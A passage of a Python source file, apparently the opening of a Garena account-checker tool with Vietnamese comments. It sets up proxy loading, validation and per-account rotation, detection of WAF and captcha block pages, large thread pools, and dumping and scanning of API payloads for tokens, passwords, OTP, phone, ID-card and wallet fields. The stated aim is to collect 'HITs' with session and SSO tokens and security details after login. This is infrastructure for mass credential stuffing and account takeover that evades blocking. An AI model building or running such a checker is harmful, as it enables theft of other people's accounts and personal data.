import socket
import struct
import hashlib
import os
import json
import time
import sys
import random
import re
import unicodedata
import urllib.parse
import uuid
import threading
import datetime as _dt
from concurrent.futures import ThreadPoolExecutor, as_completed
from io import BytesIO

try:
    import cv2
    import numpy as _np
except ImportError:
    cv2 = None
    _np = None

try:
    from PIL import Image, ImageFilter
except ImportError:
    Image = None
    ImageFilter = None

try:
    import ddddocr
except ImportError:
    ddddocr = None


class C:
    RESET  = "\033[0m"
    BOLD   = "\033[1m"
    DIM    = "\033[2m"
    # Foreground
    RED    = "\033[91m"
    GREEN  = "\033[92m"
    YELLOW = "\033[93m"
    BLUE   = "\033[94m"
    MAGENTA = "\033[95m"
    CYAN   = "\033[96m"
    WHITE  = "\033[97m"
    GRAY   = "\033[90m"
    # Background
    BG_GREEN  = "\033[42m"
    BG_RED    = "\033[41m"
    BG_YELLOW = "\033[43m"
    BG_BLUE   = "\033[44m"
    BG_CYAN   = "\033[46m"


def _enable_ansi():
    """Enable ANSI codes on Windows console."""
    if sys.platform == "win32":
        try:
            import ctypes
            kernel32 = ctypes.windll.kernel32
            kernel32.SetConsoleMode(kernel32.GetStdHandle(-11), 7)
        except Exception:
            pass


_enable_ansi()


def _c(color: str, text: str) -> str:
    """Wrap text in ANSI color (noop if not a tty)."""
    if not sys.stdout.isatty():
        return text
    return f"{color}{text}{C.RESET}"


def _is_yes(value) -> bool:
    """Normalize common YES/TRUE flags from mixed API payload types."""
    if isinstance(value, bool):
        return value
    if isinstance(value, (int, float)):
        return value != 0
    if isinstance(value, str):
        return value.strip().upper() in {
            "YES", "Y", "TRUE", "1", "ON", "BAN", "BANNED"
        }
    return False


def _norm_unix_ts(v) -> int:
    """Normalize seconds/milliseconds unix timestamp to seconds."""
    try:
        t = int(float(v or 0))
    except Exception:
        return 0
    if t <= 0:
        return 0
    # ms → s (và lỡ 2 lớp ms)
    while t > 10_000_000_000:
        t //= 1000
    # Windows fromtimestamp: roughly 1970..3000
    if t < 0 or t > 32_503_680_000:  # ~ year 3000
        return 0
    return t


def _safe_fromtimestamp(v, fmt: str = "%Y-%m-%d %H:%M:%S") -> str:
    """
    Safe datetime format for Windows — never raise OSError [Errno 22]
    when ts is ms, out-of-range, or garbage.
    """
    ts = _norm_unix_ts(v)
    if not ts:
        return ""
    # epoch / pre-2000 rác (created_time=0 → 1970) — không hiển thị
    if ts < 946_684_800:  # 2000-01-01
        return ""
    try:
        return _dt.datetime.fromtimestamp(ts).strftime(fmt)
    except (OSError, OverflowError, ValueError, TypeError):
        return ""


def _safe_dt_to_ts(dt) -> int:
    """datetime → unix seconds; Windows-safe (no Errno 22 on 1970/out-of-range)."""
    if dt is None:
        return 0
    if not isinstance(dt, _dt.datetime):
        return _norm_unix_ts(dt)
    try:
        if dt.tzinfo is not None:
            dt = dt.replace(tzinfo=None)
        # Windows: timestamp() fails for local times before 1970-01-01 UTC
        if dt.year < 2000:
            return 0
        ts = int(dt.timestamp())
        return _norm_unix_ts(ts)
    except (OSError, OverflowError, ValueError, TypeError):
        return 0


def _is_banned_info(ban_info) -> bool:
    """
    Detect active banned state from `banInfo` payload.
    Avoid treating every non-empty object as banned.
    """
    if ban_info is None:
        return False
    if _is_yes(ban_info):
        return True
    if isinstance(ban_info, str):
        s = ban_info.strip().lower()
        if not s:
            return False
        if s in {"no", "none", "null", "false", "0", "ok", "unbanned", "not_banned", "not banned"}:
            return False
        return "ban" in s and "unban" not in s
    if isinstance(ban_info, dict):
        if not ban_info:
            return False
        for key in ("isBan", "isBanned", "banned", "ban", "active"):
            if key in ban_info and _is_yes(ban_info.get(key)):
                return True
        for key in ("status", "state", "banStatus"):
            v = ban_info.get(key)
            if isinstance(v, str) and v.strip().lower() in {
                "banned", "ban", "active_ban", "is_banned", "locked"
            }:
                return True

        now_ts = int(time.time())

        # Common "ban until" keys from multiple APIs.
        for key in ("endTime", "banEndTime", "expireAt", "expiredAt", "unbanTime"):
            until = _norm_unix_ts(ban_info.get(key))
            if until > now_ts:
                return True

        # banTime + unbanTime window (kientuong returns this shape).
        ban_at = _norm_unix_ts(ban_info.get("banTime"))
        unban_at = _norm_unix_ts(ban_info.get("unbanTime"))
        if ban_at and unban_at and ban_at <= now_ts < unban_at:
            return True
        if ban_at and not unban_at and ban_at <= now_ts:
            return True

        return False
    if isinstance(ban_info, (list, tuple, set)):
        return any(_is_banned_info(item) for item in ban_info)
    return False


def _print_banner():
    banner = f"""
"""
    print(banner)


try:
    import requests as _requests
    _requests.packages.urllib3.disable_warnings()
    HAS_REQUESTS = True
except ImportError:
    HAS_REQUESTS = False

# Data integrity: sanitize HIT + append an toàn (flush/fsync) + JSONL recovery
try:
    import data_guard as _data_guard
except ImportError:
    _data_guard = None

# ── API dump / extra discovery (opt-in: GARENA_API_DUMP=1) ──────────────────
# Ghi raw payload + quét key lạ — không bao giờ làm mất HIT / đè field tốt.
_API_DUMP_ENABLED = os.environ.get("GARENA_API_DUMP", "").strip().lower() in (
    "1", "true", "yes", "on",
)
_API_DUMP_DIR = (os.environ.get("GARENA_API_DUMP_DIR", "") or "").strip()
_API_DUMP_LOCK = threading.Lock()
_EXTRA_KEYS_SEEN = set()
_INTERESTING_KEY_RE = re.compile(
    r"(phone|mobile|email|mail|rank|skin|shell|level|ban|password|auth|"
    r"fb|facebook|idcard|cccd|country|region|openid|token|uid|user|sso|"
    r"session|star|hero|champ|cp|bind|secure|suspicious|whitelist|avatar|"
    r"nickname|username|role|job|grade|prefill|verify|2fa|otp|wallet|"
    r"balance|diamond|coin|vip|server|guild|clan)",
    re.I,
)
# Thứ tự fetch sau login (tokens TRƯỚC TCP dài / hay block)
INFO_FETCH_ORDER = (
    "sso_key",           # CMD 442 — bắt buộc cho account center
    "session_token",     # CMD 278
    "account_security",  # HTTP account/init (Email/SĐT/CCCD/2FA)
    "login_info",        # CMD 276 region/shells
    "user_basic",        # CMD 289
    "account_info_tcp",  # CMD 342 (hay timeout — sau tokens)
    "fb_info",           # CMD 467
    "oauth_aov",         # OAuth Liên Quân
    "http_parallel",     # weekly / skins / uac / napthe / kgcamp
    "kientuong",         # player profile
)


def _api_dump_dir() -> str:
    if _API_DUMP_DIR:
        return _API_DUMP_DIR
    return os.path.join("res", "api_dumps")


def dump_api_payload(name: str, payload, meta: dict = None, force: bool = False) -> str:
    """
    Ghi raw API/TCP payload ra disk khi GARENA_API_DUMP=1 (hoặc force=True).
    Offline-safe: lỗi I/O → '' (không raise). Trả path đã ghi hoặc ''.
    """
    if not force and not _API_DUMP_ENABLED:
        return ""
    try:
        safe = re.sub(r"[^\w.\-]+", "_", str(name or "payload"))[:80] or "payload"
        base = _api_dump_dir()
        os.makedirs(base, exist_ok=True)
        ts = int(time.time() * 1000)
        path = os.path.join(base, f"{safe}_{ts}_{os.getpid()}.json")
        rec = {
            "name": str(name or ""),
            "ts": ts,
            "meta": meta if isinstance(meta, dict) else {},
            "payload": payload,
        }
        raw = json.dumps(rec, ensure_ascii=False, default=str, separators=(",", ":"))
        with _API_DUMP_LOCK:
            with open(path, "a", encoding="utf-8", newline="\n") as f:
                f.write(raw)
                f.write("\n")
                f.flush()
                try:
                    os.fsync(f.fileno())
                except Exception:
                    pass
        return path
    except Exception:
        return ""


def extra_search_keys(obj, max_depth: int = 6, max_hits: int = 100,
                      known_fields=None) -> dict:
    """
    Quét nested JSON/proto-dict tìm key thú vị chưa map vào HIT.
    Trả {path: sample_value} — không side-effect network.
    """
    known = set(known_fields or ())
    found = {}
    if obj is None:
        return found

    def _walk(node, path: str, depth: int):
        if depth > max_depth or len(found) >= max_hits:
            return
        if isinstance(node, dict):
            for k, v in node.items():
                ks = str(k)
                p = f"{path}.{ks}" if path else ks
                kl = ks.lower()
                if (
                    _INTERESTING_KEY_RE.search(ks)
                    and kl not in known
                    and p not in found
                    and v not in (None, "", [], {})
                ):
                    if isinstance(v, (str, int, float, bool)):
                        found[p] = v
                    elif isinstance(v, dict):
                        found[p] = f"<dict:{len(v)}>"
                    elif isinstance(v, (list, tuple)):
                        found[p] = f"<list:{len(v)}>"
                    else:
                        found[p] = type(v).__name__
                    try:
                        _EXTRA_KEYS_SEEN.add(kl)
                    except Exception:
                        pass
                if isinstance(v, (dict, list, tuple)):
                    _walk(v, p, depth + 1)
        elif isinstance(node, (list, tuple)):
            for i, item in enumerate(node[:30]):
                if isinstance(item, (dict, list, tuple)):
                    _walk(item, f"{path}[{i}]", depth + 1)

    try:
        _walk(obj, "", 0)
    except Exception:
        pass
    return found


def extra_dump_and_search(name: str, payload, known_fields=None,
                          meta: dict = None, force: bool = False) -> dict:
    """
    Dump raw + extra key scan. Always safe offline (no network).
    Returns {dump_path, extra_keys, name}.
    """
    path = dump_api_payload(name, payload, meta=meta, force=force)
    keys = extra_search_keys(payload, known_fields=known_fields)
    if keys and (_API_DUMP_ENABLED or force):
        try:
            dump_api_payload(
                f"{name}__extra_keys",
                keys,
                meta={"parent": name, "count": len(keys)},
                force=force,
            )
        except Exception:
            pass
    return {"dump_path": path or "", "extra_keys": keys, "name": str(name or "")}


def apply_extra_discovered_fields(result: dict, extra_keys: dict) -> int:
    """
    Map nhẹ một số key lạ hay gặp vào HIT (non-destructive).
    Trả số field mới gắn được.
    """
    if not isinstance(result, dict) or not isinstance(extra_keys, dict):
        return 0
    n = 0
    # path → value samples from extra_search
    for path, val in extra_keys.items():
        pl = str(path).lower()
        if val in (None, "", [], {}):
            continue
        try:
            if ("prefill_mobile" in pl or pl.endswith("mobile_no") or pl.endswith(".mobile")) and not _truthy_mask(result.get("masked_phone")) and not _truthy_mask(result.get("aov_prefill_mobile")):
                s = str(val).strip()
                if _truthy_mask(s) and any(ch.isdigit() for ch in s):
                    result["aov_prefill_mobile"] = s
                    result["mobile_bound"] = True
                    n += 1
            elif ("rankgradestar" in pl or pl.endswith("rank_stars") or "star_num" in pl) and not int(result.get("aov_rank_stars") or 0):
                try:
                    st = int(float(val))
                    if st > 0:
                        result["aov_rank_stars"] = st
                        n += 1
                except Exception:
                    pass
            elif ("rolejobname" in pl or pl.endswith("rank_name")) and not (result.get("aov_rank") or "").strip():
                s = str(val).strip()
                if s and not s.isdigit():
                    result["aov_rank"] = s
                    n += 1
            elif ("shell" in pl or "wallet" in pl or "balance" in pl) and isinstance(val, (int, float)):
                try:
                    sh = int(val)
                    if sh > int(result.get("shells") or 0):
                        result["shells"] = sh
                        n += 1
                except Exception:
                    pass
            elif ("level" in pl or pl.endswith(".lv")) and isinstance(val, (int, float)):
                try:
                    lv = int(val)
                    if lv > int(result.get("aov_level") or 0):
                        result["aov_level"] = lv
                        n += 1
                except Exception:
                    pass
        except Exception:
            continue
    if n:
        result["_extra_fields_applied"] = int(result.get("_extra_fields_applied") or 0) + n
    return n


# ── Server ──────────────────────────────────────────────────────────────────
HOST = "mconnect.gxx.garenanow.com"
PORT = 19000
_HOST_IP = None  # resolved lazily on first connect
_HOST_IP_lock = __import__('threading').Lock()
_KNOWN_GXX_IPS = [f"103.247.205.{i}" for i in range(14, 25)]
# VN/residential proxy ports thường là HTTP CONNECT, không phải SOCKS5.
_HTTP_PROXY_PORTS = frozenset({
    80, 81, 443, 3128, 3129, 8000, 8080, 8081, 8888, 9000, 10000, 20000, 20007,
})

def _resolve_host_ip(timeout: int = 5) -> str:
    """Resolve HOST to a connectable IP. Probe DNS + known pool, then cache."""
    global _HOST_IP
    if _HOST_IP:
        return _HOST_IP
    with _HOST_IP_lock:
        if _HOST_IP:
            return _HOST_IP

        candidate_ips = []
        try:
            infos = socket.getaddrinfo(HOST, PORT, socket.AF_INET, socket.SOCK_STREAM)
            for info in infos:
                ip = info[4][0]
                if ip not in candidate_ips:
                    candidate_ips.append(ip)
        except Exception:
            pass

        known_pool = list(_KNOWN_GXX_IPS)
        for ip in known_pool:
            if ip not in candidate_ips:
                candidate_ips.append(ip)

        for ip in candidate_ips:
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(timeout)
                s.connect((ip, PORT))
                s.close()
                _HOST_IP = ip
                return ip
            except Exception:
                continue

        try:
            _HOST_IP = socket.gethostbyname(HOST)
        except Exception:
            _HOST_IP = HOST
        return _HOST_IP

def _make_fast_socket(timeout: int = 20):
    """Create a socket optimized for speed and fast close on Windows."""
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_LINGER, struct.pack('ii', 1, 0))
    sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
    sock.settimeout(timeout)
    return sock

# ── Shared HTTP thread pool (parallel per-account HTTP fetches) ─────────────
_HTTP_POOL      = None
_HTTP_POOL_LOCK = __import__('threading').Lock()
_HTTP_SESSION_LOCAL = threading.local()

def _ensure_http_pool():
    global _HTTP_POOL
    if _HTTP_POOL is not None:
        return _HTTP_POOL
    with _HTTP_POOL_LOCK:
        if _HTTP_POOL is None:
            _HTTP_POOL = ThreadPoolExecutor(max_workers=500, thread_name_prefix='garena_http')
    return _HTTP_POOL


def _invalidate_http_session(proxy=None):
    """Drop cached requests.Session for a proxy (force fresh cookies on retry)."""
    if not HAS_REQUESTS:
        return
    proxies = _get_http_proxies(proxy) or {}
    proxy_key = proxies.get("http", "")
    cache = getattr(_HTTP_SESSION_LOCAL, "cache", None)
    if not cache or proxy_key not in cache:
        return
    try:
        cache[proxy_key].close()
    except Exception:
        pass
    del cache[proxy_key]


def _get_http_session(proxy=None):
    """Reuse requests.Session per thread + proxy to reduce connection churn."""
    if not HAS_REQUESTS:
        return None
    proxies = _get_http_proxies(proxy) or {}
    proxy_key = proxies.get("http", "")
    cache = getattr(_HTTP_SESSION_LOCAL, "cache", None)
    if cache is None:
        cache = {}
        _HTTP_SESSION_LOCAL.cache = cache
    sess = cache.get(proxy_key)
    if sess is None:
        sess = _requests.Session()
        sess.verify = False
        try:
            from requests.adapters import HTTPAdapter
            adapter = HTTPAdapter(pool_connections=64, pool_maxsize=64, max_retries=0)
            sess.mount("http://", adapter)
            sess.mount("https://", adapter)
        except Exception:
            pass
        if proxies:
            sess.proxies = proxies
        cache[proxy_key] = sess
    else:
        sess.proxies = proxies
    try:
        sess.cookies.clear()
        sess.headers.clear()
    except Exception:
        pass
    return sess


# ── Proxy ───────────────────────────────────────────────────────────────────
_proxy_list = []   # list of (ip, port, user, password) or (ip, port, None, None)
_proxy_idx  = 0
_proxy_deck = []
_proxy_lock = __import__('threading').Lock()
_save_lock  = __import__('threading').Lock()
_print_lock = __import__('threading').Lock()
_QUIET_BULK = False
_thread_ctx = threading.local()
_PROXY_ROTATE_MODE = False

# Cache: (ip, port) -> 'socks5' | 'http'  (detected on first use)
_proxy_type_cache: dict = {}
_proxy_type_lock  = __import__('threading').Lock()
_DIRECT_MAX_WORKERS = 72
_DIRECT_CONNECT_ATTEMPTS = 2
_DIRECT_LOGIN_RETRIES = 1
_DIRECT_LOGIN_TIMEOUT = 5
_INFO_FETCH_TIMEOUT = 28
_ACCT_SEC_RETRIES = 3
_ACCT_SEC_HTTP_TIMEOUT = 15
_TCP_INFO_RETRIES = 2
_SSO_KEY_RETRIES = 3
_SKIN_FETCH_RETRIES = 2
_SKIN_HTTP_TIMEOUT = 14

# ── Connection Semaphore ────────────────────────────────────────────────────
# Gioi han so socket TCP mo dong thoi, tranh Windows het ephemeral port (WinError 10048).
# Neu chay nhieu threads, day la cai fix thuc su ── threads co the cao tuy muon
# nhung chi toi da _MAX_CONN socket duoc ket noi cung luc.
_MAX_CONN  = 100                            # chinh soban nay neu can
_conn_sem  = __import__('threading').Semaphore(_MAX_CONN)

def load_proxies(filepath: str):
    """Load proxies from file.
    Formats: ip:port, ip:port:user:pass, http(s)://ip:port, socks5://ip:port.
    """
    global _proxy_list, _proxy_idx, _proxy_deck
    proxies = []
    scheme_cache = {}
    with open(filepath, encoding="utf-8") as f:
        for line in f:
            line = line.strip()
            if not line or line.startswith('#'): continue
            try:
                scheme = ""
                if "://" in line:
                    parsed = urllib.parse.urlparse(line)
                    scheme = (parsed.scheme or "").lower()
                    host = (parsed.hostname or "").strip()
                    port = int(parsed.port)
                    user = urllib.parse.unquote(parsed.username or "").strip() or None
                    pw = urllib.parse.unquote(parsed.password or "").strip() or None
                    proxy = (host, port, user, pw)
                    proxies.append(proxy)
                    if scheme.startswith("socks"):
                        scheme_cache[(host, port)] = "socks5"
                    elif scheme in {"http", "https"}:
                        scheme_cache[(host, port)] = "http"
                    continue
                parts = line.split(':')
                if len(parts) >= 4:
                    proxies.append((parts[0].strip(), int(parts[1]), parts[2].strip(), ':'.join(parts[3:]).strip()))
                elif len(parts) >= 2:
                    p = (parts[0].strip(), int(parts[1]), None, None)
                    proxies.append(p)
                    scheme_cache[(p[0], p[1])] = _guess_proxy_type(p[1])
            except (TypeError, ValueError):
                continue
    with _proxy_lock:
        _proxy_list = proxies
        _proxy_idx = 0
        _proxy_deck = []
    if scheme_cache:
        with _proxy_type_lock:
            _proxy_type_cache.update(scheme_cache)


def _proxy_key(proxy):
    if not proxy:
        return None
    return proxy[0], proxy[1]


def _mark_proxy_good(proxy):
    return


def _remove_proxy(proxy, reason: str = "") -> bool:
    """Remove a dead/blocked proxy from the active rotation."""
    global _proxy_list, _proxy_idx, _proxy_deck
    key = _proxy_key(proxy)
    if not key:
        return False
    with _proxy_lock:
        old_len = len(_proxy_list)
        if not old_len:
            return False
        _proxy_list = [p for p in _proxy_list if _proxy_key(p) != key]
        _proxy_deck = [p for p in _proxy_deck if _proxy_key(p) != key]
        removed = len(_proxy_list) != old_len
        if removed:
            _proxy_idx %= max(1, len(_proxy_list))
    with _proxy_type_lock:
        _proxy_type_cache.pop(key, None)
    return removed


def _mark_proxy_bad(proxy, reason: str = ""):
    key = _proxy_key(proxy)
    if not key:
        return
    _remove_proxy(proxy, reason)


def _guess_proxy_type(port: int) -> str:
    """Heuristic: VN proxy port 20007 etc. are HTTP CONNECT, not SOCKS5."""
    return "http" if int(port) in _HTTP_PROXY_PORTS else "socks5"


def _proxy_tcp_alive(proxy, timeout: int = 4) -> bool:
    """Quick check: proxy host:port accepts TCP (filters WinError 10061)."""
    if not proxy:
        return False
    ip, port = proxy[0], int(proxy[1])
    s = None
    try:
        s = socket.create_connection((ip, port), timeout=timeout)
        return True
    except Exception:
        return False
    finally:
        if s:
            try:
                s.close()
            except Exception:
                pass


def _pick_live_proxy(acc_idx: int = 0, max_scan: int = 25):
    """Return first proxy that accepts TCP; rotate from acc_idx."""
    with _proxy_lock:
        pool = list(_proxy_list)
    if not pool:
        return None
    n = len(pool)
    max_scan = max(1, min(int(max_scan or 1), n))
    for i in range(max_scan):
        proxy = pool[(acc_idx + i) % n]
        if _proxy_tcp_alive(proxy):
            return proxy
        _mark_proxy_bad(proxy, "proxy_tcp_dead")
    return None


def _garena_connect_targets() -> list:
    """Hostname + IP candidates for proxy tunnel / direct connect."""
    targets = []
    for t in (HOST, _resolve_host_ip()):
        if t and t not in targets:
            targets.append(t)
    for ip in _KNOWN_GXX_IPS:
        if ip not in targets:
            targets.append(ip)
    return targets


def _test_proxy(proxy, timeout: int = 6) -> str:
    """Quick test a proxy. Returns 'socks5', 'http', or raises exception."""
    ip, port, user, pw = proxy
    # Test SOCKS5
    s = None
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(timeout)
        s.connect((ip, port))
        s.sendall(b'\x05\x02\x00\x02' if user and pw else b'\x05\x01\x00')
        resp = s.recv(2)
        if len(resp) == 2 and resp[0] == 5 and resp[1] in (0, 2):
            return 'socks5'
    except Exception:
        pass
    finally:
        try:
            if s:
                s.close()
        except Exception:
            pass
    # Test HTTP CONNECT
    s = None
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(timeout)
        s.connect((ip, port))
        connect_line = 'CONNECT 1.1.1.1:80 HTTP/1.1\r\nHost: 1.1.1.1:80\r\n'
        if user and pw:
            import base64
            cred = base64.b64encode(f"{user}:{pw}".encode()).decode()
            connect_line += f"Proxy-Authorization: Basic {cred}\r\n"
        connect_line += "\r\n"
        s.sendall(connect_line.encode())
        resp = s.recv(32)
        if b'HTTP' in resp or b'200' in resp or b'407' in resp:
            return 'http'
    except Exception:
        pass
    finally:
        try:
            if s:
                s.close()
        except Exception:
            pass
    raise ConnectionError(f"Proxy {ip}:{port} không phản hồi (dead/cần auth)")

def validate_proxies_tcp(print_fn=print, batch_size: int = 100, timeout: int = 3) -> int:
    """Fast filter: drop proxies that refuse TCP (WinError 10061 / timeout)."""
    global _proxy_list, _proxy_idx, _proxy_deck
    if not _proxy_list:
        return 0
    with _proxy_lock:
        proxies = list(_proxy_list)
    live = []
    dead = 0
    batch_size = max(1, min(int(batch_size or 100), 200))
    total = len(proxies)
    for start in range(0, total, batch_size):
        batch = proxies[start:start + batch_size]
        with ThreadPoolExecutor(max_workers=len(batch)) as ex:
            futs = {ex.submit(_proxy_tcp_alive, p, timeout): p for p in batch}
            for fut in as_completed(futs):
                proxy = futs[fut]
                if fut.result():
                    live.append(proxy)
                else:
                    dead += 1
        print_fn(_c(C.GRAY, f"  TCP batch {min(start + len(batch), total)}/{total} | live={len(live)} | dead={dead}"))
    with _proxy_lock:
        _proxy_list = live
        _proxy_idx = 0
        _proxy_deck = []
    if dead:
        print_fn(_c(C.RED, f"  [!] {dead} proxy TCP chet (10061/timeout) da loai."))
    if live:
        print_fn(_c(C.GREEN, f"  [✓] {len(live)} proxy TCP con song."))
    else:
        print_fn(_c(C.RED, "  [!!] Khong co proxy nao con song!"))
    return len(live)


def validate_proxies(print_fn=print, batch_size: int = 100, timeout: int = 4) -> int:
    """Test loaded proxies in bounded parallel batches and remove dead ones."""
    global _proxy_list, _proxy_idx, _proxy_deck
    if not _proxy_list:
        return 0
    with _proxy_lock:
        proxies = list(_proxy_list)
    live = []
    dead = 0

    def _validate_one(proxy):
        ip, port = proxy[0], proxy[1]
        try:
            return proxy, _test_proxy(proxy, timeout=timeout), None
        except Exception as exc:
            return proxy, None, exc

    batch_size = max(1, min(int(batch_size or 100), 300))
    total = len(proxies)
    for start in range(0, total, batch_size):
        batch = proxies[start:start + batch_size]
        with ThreadPoolExecutor(max_workers=len(batch)) as ex:
            futures = [ex.submit(_validate_one, proxy) for proxy in batch]
            for fut in as_completed(futures):
                proxy, ptype, exc = fut.result()
                if ptype:
                    ip, port = proxy[0], proxy[1]
                    with _proxy_type_lock:
                        _proxy_type_cache[(ip, port)] = ptype
                    live.append(proxy)
                else:
                    dead += 1
        print_fn(_c(C.GRAY, f"  Proxy batch {min(start + len(batch), total)}/{total} | live={len(live)} | dead={dead}"))

    with _proxy_lock:
        _proxy_list = live
        _proxy_idx = 0
        _proxy_deck = []
    if dead:
        print_fn(_c(C.RED, f"  [!] {dead} proxy chết/không phản hồi đã bị loại bỏ."))
    if not live:
        print_fn(_c(C.RED, "  [!!] Không có proxy nào hoạt động! Checker sẽ dùng kết nối trực tiếp."))
    else:
        print_fn(_c(C.GREEN, f"  [✓] {len(live)} proxy hoạt động."))
    return len(live)


_BLOCKED_BODY_HINTS = (
    'datadome', 'access denied', 'blocked', 'captcha-delivery',
    'cloudflare', 'forbidden country', 'request blocked',
    'please enable cookies', 'cf-ray', 'attention required',
)
# Lỗi proxy / gateway — không phải 404/401 từ Garena.
_PROXY_GATEWAY_FAIL_CODES = {407, 502, 503, 504}
# HTTP 1xx-4xx = server Garena đã phản hồi qua proxy → coi là ĐẠT (kể cả 401/404).
# Chỉ fail khi: timeout, lỗi kết nối proxy, gateway 407/502/503/504, hoặc 403/5xx có body WAF.


def _response_body_snippet(resp, limit: int = 800) -> str:
    try:
        return (getattr(resp, 'text', '') or '')[:limit].lower()
    except Exception:
        return ''


def _http_probe_reachable(resp, probe_name: str = "") -> tuple:
    """
    Kiểm tra proxy có TỚI ĐƯỢC server Garena không (không cần API trả 200).
    Trả về (ok: bool, detail: str) — detail dùng log/debug.
    """
    if resp is None:
        return False, "no_response"
    code = int(getattr(resp, 'status_code', 0) or 0)
    if code <= 0:
        return False, "status_0"

    body = _response_body_snippet(resp)
    if any(h in body for h in _BLOCKED_BODY_HINTS):
        return False, f"blocked_body HTTP {code}"

    if code in _PROXY_GATEWAY_FAIL_CODES:
        return False, f"proxy_gateway HTTP {code}"

    # 401/404/400 = chưa login hoặc thiếu param — bình thường khi probe không có token.
    if 100 <= code < 500:
        return True, f"reachable HTTP {code}"

    # 5xx: server đã nhận request qua proxy; chỉ fail nếu body giống WAF/block.
    if code >= 500:
        return True, f"reachable HTTP {code}"

    return False, f"unknown HTTP {code}"


# Probe proxy chỉ cần tới được trang Garena VN (nhẹ, đủ lọc proxy chết/block).
_GARENA_PROBE_URL = "https://www.garena.vn/"


def _probe_garena_vn(proxy, timeout: int = 8) -> tuple:
    """Probe https://www.garena.vn/ qua proxy. Returns (ok, detail)."""
    if not HAS_REQUESTS:
        return False, "no_requests"
    sess = None
    try:
        sess = _requests.Session()
        sess.verify = False
        # Random UA giống luồng check thật (desktop browser)
        headers = {"User-Agent": _random_desktop_browser_ua()}
        resp = sess.get(
            _GARENA_PROBE_URL,
            headers=headers,
            timeout=timeout,
            verify=False,
            proxies=_get_http_proxies(proxy),
            allow_redirects=True,
        )
        ok, detail = _http_probe_reachable(resp, "garena.vn")
        return ok, detail
    except Exception as exc:
        err = str(exc).lower()
        if 'proxy' in err:
            return False, f"proxy_error ({exc})"
        if 'timeout' in err or 'timed out' in err:
            return False, "timeout"
        if 'connection' in err or 'connect' in err:
            return False, f"connection_error ({exc})"
        return False, f"error ({exc})"
    finally:
        if sess:
            try:
                sess.close()
            except Exception:
                pass


def _validate_proxy_garena_all(proxy, timeout: int = 8):
    """
    Proxy phải handshake được + tới được https://www.garena.vn/.
    Returns (ok, failed_api, detail).
    """
    ip, port = proxy[0], proxy[1]
    try:
        ptype = _test_proxy(proxy, timeout=min(timeout, 6))
        with _proxy_type_lock:
            _proxy_type_cache[(ip, port)] = ptype
    except Exception as exc:
        return False, "proxy_handshake", str(exc)

    ok, detail = _probe_garena_vn(proxy, timeout=timeout)
    if not ok:
        return False, "garena.vn", detail
    return True, "", "all_ok"


def validate_proxies_garena(print_fn=print, batch_size: int = 50, timeout: int = 8) -> int:
    """Validate proxies via https://www.garena.vn/. Drop any that fail."""
    global _proxy_list, _proxy_idx, _proxy_deck, _PROXY_ROTATE_MODE
    if not _proxy_list:
        return 0
    with _proxy_lock:
        proxies = list(_proxy_list)
    live = []
    dead = 0
    fail_stats = {}
    fail_samples = {}

    def _validate_one(proxy):
        ok, failed_api, detail = _validate_proxy_garena_all(proxy, timeout=timeout)
        return proxy, ok, failed_api, detail

    batch_size = max(1, min(int(batch_size or 50), 100))
    total = len(proxies)
    print_fn(_c(C.YELLOW, f"  Kiem tra {total} proxy qua {_GARENA_PROBE_URL} ..."))
    print_fn(_c(C.GRAY, "  [i] HTTP 2xx/3xx/4xx = DAT (toi duoc server)."))
    print_fn(_c(C.GRAY, "  [i] Chi FAIL: timeout, loi proxy, 407/502/503/504, hoac body WAF/block."))
    for start_i in range(0, total, batch_size):
        batch = proxies[start_i:start_i + batch_size]
        with ThreadPoolExecutor(max_workers=len(batch)) as ex:
            futures = [ex.submit(_validate_one, proxy) for proxy in batch]
            for fut in as_completed(futures):
                proxy, ok, failed_api, detail = fut.result()
                if ok:
                    live.append(proxy)
                else:
                    dead += 1
                    fail_stats[failed_api] = fail_stats.get(failed_api, 0) + 1
                    if failed_api not in fail_samples:
                        fail_samples[failed_api] = detail
        print_fn(_c(C.GRAY, f"  Proxy batch {min(start_i + len(batch), total)}/{total} | pass={len(live)} | fail={dead}"))

    with _proxy_lock:
        _proxy_list = live
        _proxy_idx = 0
        _proxy_deck = []
    if dead:
        print_fn(_c(C.RED, f"  [!] {dead} proxy loi/khong toi duoc garena.vn da bi loai."))
        top = sorted(fail_stats.items(), key=lambda x: -x[1])[:6]
        for api_name, cnt in top:
            sample = fail_samples.get(api_name, "")
            print_fn(_c(C.GRAY, f"      - {api_name}: {cnt} proxy  (vd: {sample})"))
    if not live:
        print_fn(_c(C.RED, "  [!!] Khong co proxy nao toi duoc https://www.garena.vn/ !"))
    else:
        print_fn(_c(C.GREEN, f"  [✓] {len(live)} proxy dat chuan (garena.vn reachable)."))
        _PROXY_ROTATE_MODE = True
        print_fn(_c(C.CYAN, "  [i] Che do xoay proxy: 1 proxy / 1 acc (round-robin)."))
    return len(live)


def _next_proxy():
    """Return one proxy from a shuffled deck; reshuffle after all active proxies are used."""
    global _proxy_idx, _proxy_deck
    with _proxy_lock:
        if not _proxy_list:
            return None
        if _PROXY_ROTATE_MODE:
            proxy = _proxy_list[_proxy_idx % len(_proxy_list)]
            _proxy_idx = (_proxy_idx + 1) % len(_proxy_list)
            return proxy
        if not _proxy_deck:
            _proxy_deck = list(_proxy_list)
            random.shuffle(_proxy_deck)
            _proxy_idx = 0
        return _proxy_deck.pop()


def _proxy_for_account_index(acc_idx: int):
    """Round-robin: acc 1→proxy[0], acc 11→proxy[0], ..."""
    with _proxy_lock:
        if not _proxy_list:
            return None
        return _proxy_list[acc_idx % len(_proxy_list)]


def _proxy_fallback_for_account(acc_idx: int, attempt: int):
    """Next live proxy when assigned proxy died mid-check."""
    with _proxy_lock:
        if not _proxy_list:
            return None
        return _proxy_list[(acc_idx + attempt) % len(_proxy_list)]

def _get_http_proxies(proxy):
    """Build requests proxies dict from proxy tuple.
    Uses socks5:// if the proxy was detected as SOCKS5 (or not yet probed),
    else http://.
    """
    if not proxy:
        return None
    ip, port, user, pw = proxy
    ptype = _proxy_type_cache.get((ip, port), _guess_proxy_type(port))
    if ptype == 'socks5':
        if user and pw:
